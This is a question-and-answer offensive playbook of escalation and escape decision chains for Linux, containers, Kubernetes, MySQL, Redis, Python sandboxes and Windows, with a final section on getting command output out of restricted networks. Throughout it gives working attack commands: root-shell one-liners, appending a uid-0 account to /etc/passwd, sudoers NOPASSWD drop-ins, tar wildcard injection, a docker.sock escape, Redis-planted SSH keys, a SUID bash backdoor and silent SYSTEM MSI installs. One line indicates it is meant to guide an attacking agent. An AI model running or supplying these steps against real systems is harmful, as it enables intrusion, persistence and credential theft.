**Q1**: Got www-data, want to find local SUID root binaries, how to triage?
**A1**: `find / -perm -4000 -type f 2>/dev/null` one-shot, then filter out standard system SUID (passwd/su/sudo/mount etc.). The remaining non-standard ones are the focus. Criterion: unfamiliar names, paths under /opt/, /usr/local/ are most suspicious.
**Q2**: The SUID found is a standard tool (like find, cp, tar, python), what now?
**A2**: GTFObins' SUID category hits directly. find -exec, cp overwriting sensitive files, tar --checkpoint, python escalation—all one-liners.
**Q3**: Found a custom SUID binary, how to analyze?
**A3**: Three steps: (1) `strings` to find hardcoded paths, system(), popen(); (2) `ltrace` to see which library functions are dynamically called, whether getenv/execvp; (3) directly `checksec`+objdump disassembly to find stack overflow/format string. Command concatenation and PATH hijack are the most common wins.
**Q4**: The custom SUID uses absolute paths and strict escaping, all old tricks fail?
**A4**: Switch to "LD_PRELOAD-related"—setuid binaries reject LD_PRELOAD by default, but if the binary doesn't set RUNPATH and loads .so from non-system directories, you can escalate by writing a malicious same-named .so into the search path; or use glibc CVE-level bugs.
**Q5**: SUID are all standard and the system is patched, walled off—where to turn?
**A5**: Switch to the capabilities dimension—`getcap -r / 2>/dev/null` to find binaries with cap_setuid/cap_dac_read_search/cap_sys_admin, which can also escalate, similar idea to SUID but often overlooked by admins.
**Q6**: Found SUID but the user isn't root (e.g. another user)?
**A6**: Still useful—lateral to that user, then check that user's sudo -l/history/keys. Pentests rarely reach root in one step; layered lateral movement is the norm.

### Linux capabilities escalation determination
**Q1**: `getcap -r / 2>/dev/null` shows a few non-standard binaries with caps, how to prioritize?
**A1**: Sort by capability danger: `cap_setuid` (directly switch uid=0) > `cap_dac_read_search` (read any file) > `cap_dac_override` (read/write any file) > `cap_sys_admin` (almost anything) > `cap_sys_ptrace` (inject into other processes) > `cap_net_admin`/`cap_net_raw` (network level). The first three directly give root or equivalent in one step.
**Q2**: A python/perl/ruby with cap_setuid+ep, how to use?
**A2**: One line: `python -c 'import os; os.setuid(0); os.system("/bin/sh")'`. cap_setuid+ep means "available and inherited by default", directly setuid(0) switches to root.
**Q3**: The binary with cap isn't a script interpreter but some business program, what now?
**A3**: Similar to SUID analysis—look for command concatenation, PATH dependency, library dependency hijack. Though cap binaries aren't fully equivalent to setuid, their LD_PRELOAD filtering rules may differ (depending on kernel and secure-execution determination), worth a try.
**Q4**: Only cap_dac_read_search, can't spawn a shell, how to use?
**A4**: Read `/etc/shadow` to crack the root hash offline, or read the root user's `~/.ssh/id_rsa`. cap_dac_read_search is equivalent to bypassing DAC read permissions, grab credentials for lateral movement.
**Q5**: getcap output is empty on the system (libcap-bin not installed or truly none), walled off—where to turn?
**A5**: Manually read `/proc/*/status` to see whether any process has caps (CapEff/CapPrm fields not all zero), infer from running processes. Or switch to the orthogonal SUID/cron/kernel exp route.
**Q6**: Has cap but the kernel is newer, cap usage blocked by seccomp/apparmor?
**A6**: Accept that single-hop escalation won't work, switch to "using cap for low-value side products"—e.g. cap_net_admin can bring up a tun tunnel as a traffic proxy, even without root it expands foothold capability.

### cron/systemd timer escalation entry points
**Q1**: Via `crontab -l`, `cat /etc/crontab`, `ls /etc/cron.*/`, `systemctl list-timers` you see root scheduled tasks, how to find injection points?
**A1**: The goal is to find "root tasks that call something the current user can write". Check: (1) whether the task script itself is writable; (2) whether sub-files sourced/included by the script are writable; (3) whether the task calls relative-path commands and the PATH prefix contains writable directories; (4) whether the task tar/rsync/find traverses current-user-writable directories and acts on matching files.
**Q2**: The task script itself is root:root 644, no direct injection point?
**A2**: Read its internal logic. Common pitfalls: calling temp files in `/tmp`, depending on a writable pip package path, redirecting stdout to a writable log (combined with log rotation's create/su entries).
**Q3**: The task runs infrequently (daily/weekly), how to speed up verification?
**A3**: Don't just wait. Use strace/inotify-tools to monitor related file access to observe whether the task has run; or read logs (/var/log/syslog, systemd journal) for last execution time and output. Find the pattern then decide the injection method.
**Q4**: Found an injection point but need write permission to a root directory (e.g. /root/backup/), what now?
**A4**: Switch to finding wildcard escalation—if cron has `tar czf backup.tar.gz *` or rsync etc. and * expands in a writable directory, write an empty file named `--checkpoint-action=exec=/tmp/x.sh`, tar will parse it as an argument. Classic wildcard injection.
**Q5**: No root scheduled tasks found on the system at all, walled off—where to turn?
**A5**: Switch to the "service/process" dimension—`ps -ef` to find root daemons, likewise find injection paths via writable scripts/configs/sockets. Or `find / -writable -type d 2>/dev/null` to find all current-user-writable directories and infer whether any root service uses them.
**Q6**: Found an injection point but it never takes effect after triggering?
**A6**: Check the cron environment: cron's PATH/HOME/USER is a minimal environment, environment variables the script assumes may be missing, causing it not to run. Check /var/spool/mail/root or cron's error output in syslog to locate.

### Linux kernel exp selection and crash risk
**Q1**: All previous routes are blocked, decide to go kernel exp, how to choose?
**A1**: `uname -a` for kernel version, `cat /etc/os-release` for distro, `arch` for architecture. Match known exps: first check whether the distro has backported patches (RHEL/Ubuntu often backport but keep the kernel version number), then pick the most stable one (e.g. Dirty COW, Dirty Pipe, pwnkit family, OverlayFS family). Criterion: distro+version+architecture all aligned before firing.
**Q2**: Multiple candidate exps, which to fire first?
**A2**: Stability first. Userland exps (pwnkit, Dirty Pipe, sudo baron samedit) are far safer than kernel exps, won't crash the target. When it really comes to kernel exps, pick the one with mature public PoC and many test reports.
**Q3**: pwnkit (polkit) has hit almost all mainstream distros, how to quickly determine exploitability?
**A3**: Check whether `/usr/bin/pkexec` exists and is SUID (`ls -l`). Almost certainly hits before the version is patched. polkit >= 0.120 installed is usually fixed. Criterion: pkexec exists + unpatched + has a compiler or can upload a precompiled binary.
**Q4**: No compiler, what now?
**A4**: Precompile on the attack machine for the target architecture+libc version, upload to /tmp and execute. If the distro is musl (Alpine), compile with musl.
**Q5**: The kernel exp crashed the target, what now?
**A5**: Accept the worst result. If in an authorized pentest, agree with the client in advance on a "crash notification window"; in CTF, a kernel exp failure usually just kills the current shell, reconnect. Criterion: leave yourself a way out before crashing (backup shell or persistence).
**Q6**: All kernel exps don't apply (patched, KASLR, SMEP/SMAP), walled off—where to turn?
**A6**: Accept that root can't be obtained, return to "maximizing use of current privileges"—lateral to other accounts, read what you can, expand toward the internal network. Root isn't the only goal.

### Docker container escape determination chain
**Q1**: After getting a shell you suspect you're in a container, how to determine?
**A1**: Four signals: (1) `/.dockerenv` or `/run/.containerenv` exists; (2) `cat /proc/1/cgroup` shows docker/kubepods/containerd; (3) `hostname` is short hex or pod-like; (4) process tree PID 1 isn't systemd/init but an application process. Any hit means container.
**Q2**: After determining it's a container, what to probe first?
**A2**: Probe "how privileged the container is". `capsh --print` for the cap list; `ls -la /dev/` for host disk devices (/dev/sda etc.) mapped in; `mount` for sensitive directories mounted in (/, /var/run/docker.sock, /proc, /root); `cat /proc/self/status | grep Cap` for CapEff. Criterion: any anomaly means there's a chance.
**Q3**: docker.sock is mounted in, how to escape?
**A3**: `curl --unix-socket /var/run/docker.sock http://x/containers/create` to start a privileged container with host root fs mounted, entering it gives host root. docker.sock equals full docker daemon privileges.
**Q4**: Privileged container (all caps given), how to escape?
**A4**: Classic cgroup notify_on_release trick: mount cgroup, write release_agent pointing to a host-executable script, when release triggers it runs as host root. Or directly mount the host disk then chroot. Criterion: if CapEff is ffffffffff full privileges, it's definitely playable.
**Q5**: Unprivileged, no mounts, minimal caps ordinary container, can't escape (walled off)—where to turn?
**A5**: Accept that escape won't work, switch to "lateral"—other containers in the same pod/namespace in the orchestration, Service IPs, cluster-internal APIs. Or reverse SSRF from the container network to attack other services on the host. Escape isn't the only payoff, lateral is often more valuable.
**Q6**: Host PID namespace shared but no other privileges, can you escape?
**A6**: Yes. `nsenter -t 1 -m -u -i -n -p bash` (if you have the corresponding cap) to enter host namespaces. Or attack the host PID 1 process to read its memory/environment variables for credentials. This is an incomplete but still powerful boundary crossing.
### Lateral decision-making inside a Kubernetes pod
**Q1**: You determine you're inside a K8s pod (KUBERNETES_SERVICE_HOST in env) — what's the first thing to do?
**A1**: Find the ServiceAccount token: `cat /var/run/secrets/kubernetes.io/serviceaccount/token`. Having a token equals having an API access credential. In the same directory, read ca.crt and namespace. Criterion: if you can read it, point kubectl (or plain curl) at the API server and probe permissions.
**Q2**: After getting the token, how do you quickly assess permissions?
**A2**: `curl -k -H "Authorization: Bearer $TOKEN" https://KUBE/api/v1/namespaces/$NS/pods` to try listing pods. Or if kubectl works, `kubectl auth can-i --list` lays it all out. Criterion: being able to list pods/secrets/deployments means plenty of lateral surface.
**Q3**: Permissions are weak (can only get your own pod) — what now?
**A3**: See whether you can access secrets (DB credentials / cloud IAM keys / webhook tokens are common), or exec/portforward into other pods. If neither, fall back to "read env vars + mounted volumes" — ConfigMaps/Secrets are often mounted directly, read-and-take.
**Q4**: The cluster API network is unreachable (NetworkPolicy restrictions) — what now?
**A4**: Pivot to the "cloud metadata" dimension — 169.254.169.254 to grab temporary cloud IAM role credentials (EKS/GKE/AKS all have variants), then use the cloud SDK to move laterally to S3/OSS/other instances. Pods inside K8s often carry broad IAM.
**Q5**: Metadata is also blocked (IMDSv2 enforced token or hop limit blocked), walled off — where to turn?
**A5**: Pivot to "in-cluster services" — other services in the pod network often have no auth (internal trust model); scan the ClusterIP range for unauthenticated panels/unauthorized APIs. Lateral movement doesn't require admin.
**Q6**: The goal is cluster admin, the current token's permissions are too low, any other tricks?
**A6**: See whether you can go the CVE route (kubelet read-only 10255, read/write 10250 unauthenticated; etcd unauthenticated; API server ~/kube-controller-manager edge CVEs). Or social engineering: check the pod for a kubeconfig left behind by a developer.

### Which writable sensitive file to go for
**Q1**: Recon finds `/etc/passwd` writable (or `/etc/shadow`, `sudoers`, `/etc/pam.d/*`) — which do you hit first?
**A1**: Priority: passwd (simplest) > sudoers (next simplest, one line adding NOPASSWD) > shadow (need to know your own account to add a hash) > pam (change config to bypass auth, complex but powerful). Criterion: do the smallest change first.
**Q2**: passwd is writable — how exactly do you use it?
**A2**: Append a line `attacker:$1$known$hash:0:0:root:/root:/bin/bash` (custom password hash, uid=0). Or generate with openssl passwd -1. After appending, `su attacker` with the password gives root. Criterion: appending doesn't affect existing accounts, almost no side effects.
**Q3**: Only shadow is writable and passwd is read-only — what now?
**A3**: Change the password hash field of the root line to a salted result of a known hash, then `su root` with your password. Risk: changing the root password may trigger monitoring alerts. Judge based on delivery urgency.
**Q4**: sudoers is writable but one syntax error breaks everything — what's the safest edit?
**A4**: Add a new file under `sudoers.d/` instead of editing the main file: `echo 'attacker ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/x`. A syntax error only breaks that file. Criterion: prefer "add" over "modify".
**Q5**: All paths are read-only, pam is read-only too, walled off — where to turn?
**A5**: Pivot to the "service config" dimension — config files of root services (nginx/apache/mysql) are often group-writable; edit the config to inject execution (nginx add a lua block, apache add a handler, mysql change general_log in my.cnf to a web directory to write logs as a shell).
**Q6**: Service configs are all read-only too — where else to look?
**A6**: Pivot to the "crontab user section" — if a file under /var/spool/cron/crontabs/ is writable by another user's group, edit to inject. Or /etc/cron.d/ has root permissions but the directory is world-writable (rare but exists, misconfiguration). Writing is the most direct path in Linux privilege escalation; finding writable targets is itself the main line.

### PATH hijacking paired with cron/SUID scenarios
**Q1**: You find a root script (cron or SUID wrapper) using a command without a path (like `ls`, `awk`) — how do you hijack it?
**A1**: The premise is that the script's PATH variable prefix includes a directory writable by the current user. Craft a malicious command of the same name into that directory; when root executes, our version is hit first. Criterion: first read the script to confirm the command is a relative path + determine the PATH at script runtime.
**Q2**: cron's default PATH is /usr/bin:/bin, and the current user has no write permission there — what now?
**A2**: Check whether the script itself has `PATH=/tmp:$PATH` or sources a config containing PATH. Or check whether it uses `sudo -E` preserving the caller's environment PATH (more common with sudo). cron's own PATH is strict, hard to hijack.
**Q3**: A SUID binary execvp's a command without a path — how do you attack it?
**A3**: In a SUID context glibc sanitizes some env vars but doesn't clear PATH — write the malicious command into some directory, then `PATH=thatdir /suid_binary` runs directly; SUID preserving PATH hits the malicious command. Criterion: strace once to see what commands it calls.
**Q4**: The command uses an absolute path with no PATH dependency — can you hijack a library?
**A4**: SUID doesn't honor LD_PRELOAD but sometimes honors LD_AUDIT, and honors RPATH/RUNPATH if relative paths exist. Or attack the config file the command depends on (if the config is writable).
**Q5**: All of the above fails, walled off — where to turn?
**A5**: Pivot to "script file racing" — if a root cron periodically does `cp /home/*/report.log /var/root/`, within the time window you can create a symlink of the same name pointing elsewhere, or TOCTOU-tamper the file content. The race window is small but feasible.
**Q6**: The target doesn't allow downloading payloads with external tools — what now?
**A6**: The malicious command can be a shell script (no compilation needed), one line `chmod u+s /bin/bash` or `cp /bin/bash /tmp/rootbash && chmod u+s /tmp/rootbash`; after root executes it, the SUID bash persists, and `/tmp/rootbash -p` is root any time.

### MySQL UDF privilege escalation decision
**Q1**: You have the local MySQL root password or direct socket access, want UDF privilege escalation — what's the criterion?
**A1**: Three conditions: (1) MySQL runs as root or a high-privilege user (common); (2) `secure_file_priv` is empty or points to a writable plugin_dir directory; (3) the plugin_dir path is known (`show variables like 'plugin_dir'`) and writable. Criterion: all three present means go UDF.
**Q2**: secure_file_priv has a value and plugin_dir isn't writable — what now?
**A2**: Newer MySQL defaults secure_file_priv to a value (/var/lib/mysql-files/), so you can't write the plugin dir. Pivot: turn on mysql general_log writing the log to a web directory, and use select statements to write a PHP shell.
**Q3**: The version supports UDF but the udf.so file is missing and there's no external download — what now?
**A3**: The udf binary is small; base64-encode it, insert into a blob table via SQL, then select ... into dumpfile to plugin_dir. Fully offline. Criterion: hex/base64 upload paths are built-in SQL-layer capabilities, barely limited by network.
**Q4**: create function errors out with symbol not found — what now?
**A4**: The UDF so's symbol exports must match the MySQL version. Use the so from sqlmap's built-in or the mysqludf-sys project matching the MySQL major version. If the version is obscure, compile it yourself with gcc.
**Q5**: The whole UDF set fails, secure_file_priv deadlocks, walled off — where to turn?
**A5**: Pivot to "getting data from MySQL" — UDF is for privilege escalation; getting data via SELECT INTO or plain mysqldump is enough. If the goal is data not root, UDF isn't necessary.
**Q6**: The MySQL service doesn't run as root, UDF only gets the mysql user — is it still worth it?
**A6**: Yes. The mysql user can often read all web app configs and access other users' upload directories, continuing lateral movement. UDF is a foothold upgrade even without root.

### Redis unauthenticated local file-write privilege escalation path
**Q1**: Local Redis is unauthenticated, you want to escalate to root through it — how?
**A1**: Check what user Redis runs as: root means write `authorized_keys` to /root/.ssh/ and a crontab to /etc/cron.d/; non-root (the common redis user) means write to a redis-writable directory, then move laterally. Criterion: the redis process uid determines where you can write.
**Q2**: How exactly do you write authorized_keys?
**A2**: `CONFIG SET dir /root/.ssh; CONFIG SET dbfilename authorized_keys; SET x "\n\nssh-rsa AAAA...\n\n"; SAVE`. SAVE triggers an RDB dump to disk, the content contains the public key, and SSH accepts it (surround with newlines to keep the RDB header from polluting the key line).
**Q3**: The target /root/.ssh doesn't exist — what now?
**A3**: First check whether root allows SSH login (/etc/ssh/sshd_config PermitRootLogin). If not, switch targets — write /home/xxx/.ssh/authorized_keys (need to know an existing regular username). Or write cron.d to trigger a command.
**Q4**: When do you use the master-slave replication RCE route?
**A4**: slaveof master-slave sync on 4.x+ can load a module for RCE. When the file-write route fails (dir not writable, SSH unreachable), pivot to master-slave module loading: stand up a fake master yourself so the target pulls and loads the module from us. Criterion: target Redis version 4.x-6.x, module loading not disabled.
**Q5**: Unauthenticated but Redis runs low-privilege with a strict sandbox, walled off — where to turn?
**A5**: Pivot to "reading credentials" — Redis often stores sessions, caches, tokens; `KEYS *` and take it all. Even without privilege escalation, grabbing an app session or admin token is a big win.
**Q6**: On the network the target Redis only listens on a unix socket — can you connect?
**A6**: Yes. After getting a shell, `redis-cli -s /path/to/redis.sock`, or nc -U. Local unix socket permissions determine who can connect — read/write permission on the socket file is enough.

### Python jail / restricted eval escape
**Q1**: You get a Python restricted eval sandbox (import, __import__, compile etc. filtered) — how do you escape?
**A1**: Goal: get any object's `__class__`.__mro__[-1], i.e. object, then walk __subclasses__() to find dangerous classes. Classically look for `subprocess.Popen`, `os._wrap_close`, `warnings.catch_warnings`, etc. Criterion: finding one subclass that can indirectly exec commands wins.
**Q2**: `.` is filtered too — what now?
**A2**: Use `getattr` instead or bypass with string concatenation. `getattr(obj, "__class__")` equals obj.__class__; `chr(x)+chr(y)` to build strings then getattr. Criterion: if the filter doesn't check function call arguments, it's bypassable.
**Q3**: All keywords are filtered (the strings class, mro, subclasses can't appear) — what now?
**A3**: Use f-strings, `{}.format`, or `+` to build strings; or dict indexing `__builtins__["ex"+"ec"]`. These are runtime constructions that don't contain the keywords at compile time.
**Q4**: __builtins__ is cleared — what now?
**A4**: Go through frame objects. `(lambda: 0).__globals__` or `(lambda: 0).__code__` to get back to a frame, then from the frame get builtins. Or use a generator/coroutine's `gi_frame`/`cr_frame`.
**Q5**: The sandbox is RestrictedPython or pyodide-style true bytecode-level restriction, unescapable (walled off — where to turn)?
**A5**: Pivot to the "sandbox environment side" — the sandbox itself runs in some process; if you can use sandbox-allowed features (network requests, file reads) to trigger external vulnerabilities or do recon, you don't have to RCE inside Python.
**Q6**: The target Python is newer (3.11+) and audit hooks block exec/system — what now?
**A6**: Audit hooks log and can deny sensitive operations. Bypassing audit requires going through C extensions (ctypes direct syscall), but restricted sandboxes usually don't give ctypes. Admit it can't be hard-bypassed and pivot to the attack surface outside the sandbox.
### Got a shell but no tty - tty upgrade decision
**Q1**: The shell bounced to nc has no tty, `sudo` says sorry, must have tty, how to upgrade?
**A1**: First choice `python -c 'import pty;pty.spawn("/bin/bash")'` (same for python3). Second choice `script -q /dev/null bash`. Then `expect` or `socat`. Criterion: once you have a tty, sudo/su/vim all work.
**Q2**: python isn't there, and the shell has no script either, what to do?
**A2**: `perl -e 'exec "/bin/sh"'` to spawn a subshell sometimes works; `SHELL=/bin/bash script -qc /bin/bash /dev/null`; `ssh -o ProxyCommand=... localhost` to borrow ssh itself to spawn a pty. Just find one tool that can spawn a pty.
**Q3**: The pty is up but Ctrl+C directly kills nc, what to do?
**A3**: On the local nc side run `stty raw -echo; fg` to hand the local tty to the remote, then `export TERM=xterm; stty rows R cols C` (R/C matching your local terminal size). This step lets the remote tty fully take over the keyboard, so vim/less/tmux all work.
**Q4**: The target has no python/perl/script/socat (minimal container), blocked, need to pivot?
**A4**: Switch to "change the shell carrier" — abandon nc, use ssh (if you can plant authorized_keys) or an http tunnel (reGeorg/chisel) to get a session with a pty. Or use msfvenom's meterpreter which has built-in pty handling.
**Q5**: SSH doesn't work either, only nc, and you must be interactive, what to do?
**A5**: Upload a statically compiled `pty.py` (packaged with pyinstaller) or a static socat. There are many dependency-free static pty spawner binaries on the internet, prepare them in advance.
**Q6**: After the tty is up, backspace becomes ^H and tab has no completion, what to do?
**A6**: `export TERM=xterm-256color`, `stty sane`, or `reset`. Most of the time, correct TERM variable + correct rows/cols fixes it.

### Windows service weak permission privilege escalation
**Q1**: Got a low-priv Windows shell, want to escalate via services, what to look at first?
**A1**: `sc query type= service state= all` (or `Get-Service`) to list services, then for each use `sc qc <service name>` to check BINARY_PATH and SERVICE_START_NAME (whether LocalSystem). Criterion: LocalSystem services are the escalation targets, others are less valuable.
**Q2**: Which service misconfigurations are exploitable?
**A2**: Three types: (1) service binary path unquoted and containing spaces (classic unquoted service path); (2) service binary or its directory writable by the current user (directly swap the binary); (3) the service itself allows SERVICE_CHANGE_CONFIG (sc config to change path and restart). Tools: accesschk.exe or icacls to check one by one.
**Q3**: Found an unquoted path, how to exploit it?
**A3**: Path like `C:\Program Files\App Foo\bin.exe`, if `C:\Program.exe` or `C:\Program Files\App.exe` is writable, when the service starts Windows will try the short path first, and the malicious binary runs as SYSTEM. Criterion: check the writability of each intermediate path level.
**Q4**: Service permissions are strict and the path is correct, how else to attack?
**A4**: Switch to "service dependencies" or "DLL hijacking" — if a DLL loaded by the service hits a writable directory during PATH search, use DLL hijacking. Or check whether the service auto-restarts (RECOVERY options), and trigger a crash to force a restart loading the new binary.
**Q5**: All service configs are correct, blocked, need to pivot?
**A5**: Switch to the Windows privilege dimension — `whoami /priv` to check for SeImpersonate, SeAssignPrimaryToken, SeBackup, SeRestore, any one of them is playable (see the next chain).
**Q6**: Service changes only take effect after a system reboot, can't wait, what to do?
**A6**: With SERVICE_STOP+SERVICE_START permissions, immediately `sc stop && sc start`. If not, check whether the service crash-restarts, deliberately crash the current service (if you can trigger it). Or modify an auto-run entry to wait for the next login.

### Windows SeImpersonate / potato family selection
**Q1**: `whoami /priv` shows SeImpersonatePrivilege enabled, how to use it to escalate?
**A1**: Use the potato family — RottenPotato/JuicyPotato/PrintSpoofer/RoguePotato/GodPotato etc., same idea: induce a SYSTEM service to authenticate to our fake RPC/pipe, get the SYSTEM token then CreateProcessWithToken. Criterion: SeImpersonate is the core prerequisite, common with IIS/MSSQL/service account identities.
**Q2**: Which Potato to choose for different Windows versions?
**A2**: Before Server 2016 JuicyPotato works universally; Server 2019/Win10 1809+ needs PrintSpoofer (abusing print spooler) or RoguePotato (needs DCOM outbound to another machine); Server 2022/Win11 use GodPotato (abusing RPC over NP). Criterion: check the version first then choose, don't blindly try.
**Q3**: PrintSpoofer requires the spooler service running, what if it's disabled?
**A3**: Switch to RoguePotato (needs outbound to 445/135 to an attacker-controlled machine) or GodPotato. Criterion: if one fails switch to the next, the potato family is complementary.
**Q4**: After getting the token, CreateProcessAsUser errors, what to do?
**A4**: Two cases: (1) the token type isn't primary, need DuplicateTokenEx to convert to primary; (2) the target session number is wrong, the new process must specify session 0 or follow. Tools handle it internally, if doing the API calls manually pay attention to lpDesktop/lpCurrentDirectory.
**Q5**: No SeImpersonate but have SeBackupPrivilege, what to do?
**A5**: Switch to "registry hive dump" — SeBackup allows reading any file including SAM/SYSTEM/SECURITY hives. `reg save HKLM\SAM sam.hive` then offline secretsdump to get local hashes, then pass-the-hash.
**Q6**: All potatoes fail, Windows is fully patched, no hot exp, blocked, need to pivot?
**A6**: Switch to the Windows cloud intranet — check whether it's domain-joined (`systeminfo | findstr Domain`), if joined switch to the AD attack surface (Kerberoast, ADCS, ntlm relay), if single-host escalation fails pivot laterally to the DC.

### AlwaysInstallElevated check
**Q1**: Low-cost privilege escalation on low-priv Windows, what's the first must-check item?
**A1**: `reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` and the same path under HKLM, if both are 1 you're in — any user can install an MSI as SYSTEM. Criterion: both keys must be 1, only one doesn't work.
**Q2**: After hitting it, how to use it?
**A2**: `msfvenom -f msi -p windows/x64/exec ...` to generate the MSI, `msiexec /quiet /qn /i evil.msi` executes as SYSTEM. The whole process needs no EXP.
**Q3**: Only HKCU is 1, HKLM isn't, what to do?
**A3**: This policy only works when both keys are on. Switch to other quick items: unquoted service paths, writable service binaries, whether SYSTEM tasks in Scheduled Tasks can be modified.
**Q4**: Both keys are 1 but msiexec errors with insufficient permissions?
**A4**: Check the UAC state and whether the current user is non-admin (this trick is for non-admin, admin is instead affected by UAC). Or use `/qb` instead of `/qn`, or change the payload.
**Q5**: Neither key is 1, policy off, blocked, need to pivot?
**A5**: Switch to other common Windows misconfiguration enumeration (winPEAS-style thinking, the agent should have a built-in checklist): UAC bypass, UAC virtual store, writable startup directory, Startup Registry Run keys, Scheduled Task weak permissions, credentials stored in Credential Manager.
**Q6**: Already able to escalate by installing an MSI, but don't want to leave an MSI on disk, what to do?
**A6**: msiexec supports installing from an http/smb URL, payload doesn't land on disk; or use a small MSI that only adds an account to the Administrators group, delete after install. Criterion: the less that lands, the fewer IoCs.

### Outbound restricted, execution succeeds but no output - output channel selection
**Q1**: RCE is achieved but no output, the target doesn't allow outbound to the internet, how to get output?
**A1**: Switch channels by priority: (1) HTTP response inline output (stuff the command output into the current request response); (2) write a file to a web-accessible directory then GET; (3) DNS exfil (dnslog); (4) side channel (time blind, error blind); (5) intranet callback to an intermediate jump host. Criterion: the target network policy decides which one works.
**Q2**: In a disable_functions scenario, the command runs via LD_PRELOAD spawning a forked child process, and the main PHP doesn't wait, how to inline the output?
**A2**: In the LD_PRELOAD so you can write the command output to a file `/tmp/x.out`, then have the PHP layer `file_get_contents('/tmp/x.out')` read it back into the response body. Criterion: file bridging is the most stable channel, almost unrestricted.
**Q3**: The target's open_basedir blocks /tmp, what to do?
**A3**: Write to a location within the web directory that PHP has permission to write, or write to /dev/shm (rarely blocked). Or have the so pass the output back to PHP fd 1 via a pipe (requires the command and PHP fd to be associated).
**Q4**: No write permission at all, no outbound, can you encode via response headers/HTTP status code?
**A4**: Yes. Execute a small command per request, encode the output as a status code number or header length, reconstruct over multiple requests. Slow transfer but feasible, suitable for small data (flags/passwords).
**Q5**: The target has a strict egress filter, DNS doesn't go out either, blocked, need to pivot?
**A5**: Switch to "intranet jump host" — first find an intranet host the target can reach (intranet web, internal DNS), use it as a relay: bounce to that host first then out from there. Or use an ICMP tunnel (if ICMP goes out), TCP over DNS to an intranet DNS server (some intranet DNS allows recursion).
**Q6**: All exfil fails, how to deliver results?
**A6**: Switch to "minimal information return" — only take the key 1KB of data (passwords, keys), return it encoded via HTTP cache markers, cookies, URL segments. Pentest final delivery often only needs a few dozen bytes of key secret.
